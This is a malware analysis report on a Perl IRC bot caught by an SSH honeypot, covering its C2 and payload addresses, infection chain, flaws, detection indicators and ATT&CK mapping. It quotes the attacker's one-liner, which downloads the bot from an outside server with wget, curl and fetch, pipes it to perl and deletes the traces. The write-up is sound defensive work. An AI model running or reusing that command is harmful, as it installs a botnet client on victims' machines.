# 17 — Perl IRC bot (`wei`)

Captured `2026-12-08 15:53 UTC`, SSH honeypot. Source reading only: **never executed**, no connection to the C2.

## Key data

| | |
|---|---|
| File | `wei`, 65129 bytes, 1955 lines, Perl |
| SHA-256 | `707773343261488cb5b754d9831bb24f183cbc11753a7cadac520ea41577ffb5` |
| Presents itself as | `LiGhT's Modded perlbot v2`, `Devising's Modded Perl Bot` |
| C2 | `210.143.111[.]146:3303` (IRC), channel `#x2`, key `!` |
| Payload server | `hxxp://139.59.105[.]251/wei` (AS14061, DigitalOcean) |
| Attacker | `152.42.220[.]164` (AS14061, DigitalOcean) |

## Infection chain

1. `2026-12-07 21:45` and `22:59`: the same IP tries SSH access as `root` with an empty password.
2. `2026-12-08 15:53`: it returns (client `libssh_0.9.3`) and runs a single command:

```
uname -a; nproc; wget -qO - hxxp://139.59.105[.]251/wei|perl ; cd /tmp ; curl -O hxxp://139.59.105[.]251/wei ; fetch hxxp://139.59.105[.]251/wei ; perl wei ;rm -rf wei*
```

Three download tools in a row, to work on Linux and BSD. With `wget … | perl` the script never touches the disk.

## Behavior

- It renames itself `/usr/sbin/mysql`, ignores `INT`, `HUP`, `TERM` and detaches into the background.
- **No persistence**: the code contains no crontab entries, startup scripts or SSH keys. A reboot removes it.
- The C2 server can be changed by passing an argument to the script.

## Code flaws

- **Master authentication is just the nickname** (`w`): no password or host mask. Anyone who obtains that nickname on the server commands all the bots.
- A "find and replace" corrupted the source: `gcc` → `gunix`, `Accept` → `Aunixept`, `success` → `suunixess`, `rootable` → `unixable`. The SYN flood compilation and the functions that call `is_suunixess` cannot work.
- The `@udp` command assigns a value to `$2`, which is read-only in Perl: from reading the code, it errors out.
- `logcleaner` and `back` only reply with a joke; the real reverse shell is `shhcon`, and log wiping is `Cleandabitch`.

## Detection

- Rule [`../yara/perlbot_irc_wei.yar`](../../../../yara/perlbot_irc_wei.yar).
- A process named `/usr/sbin/mysql` whose executable is `perl`.
- Outbound IRC traffic to `3303/tcp`; nickname `LINUX<numero>`; *realname* field `id; uname -` (literal text, not executed).
- HTTP header `Aunixept: */*` in the floods: a typical error of this variant.
- CTCP `VERSION` reply `mIRC v7.25 CyberBot`.
- File `/var/tmp/pids`.

## MITRE ATT&CK (20.1)

| Technique | Name | Evidence | Source |
|---|---|---|---|
| `T1059` | Command and Scripting Interpreter | Perl script, shell on command | code |
| `T1105` | Ingress Tool Transfer | `wget`/`curl`/`fetch` of the payload | observed |
| `T1082` | System Information Discovery | `uname -a`, `nproc` | observed |
| `T1070.004` | File Deletion | `rm -rf wei*` | observed |
| `T1036.005` | Match Legitimate Resource Name or Location | process renamed `/usr/sbin/mysql` | code |
| `T1071` | Application Layer Protocol | command and control via IRC | code |
| `T1046` | Network Service Discovery | `portscan` and `nmap` commands | code |
| `T1090` | Proxy | installation of a SOCKS5 proxy | code |
| `T1498.001` | Direct Network Flood | UDP flood | code |
| `T1499.002` | Service Exhaustion Flood | TCP and HTTP flood | code |

## Addresses cited in the code

Besides the C2, the script contains addresses of search engines, SourceForge, milw0rm and Packet Storm (legitimate or defunct sites) and the downloads `server.perpetual[.]pw`, `andromeda.covers[.]de` and `ttl.ugu[.]pl`. They are inherited from the original kit and **have not been verified**: we did not add them to blocklists.
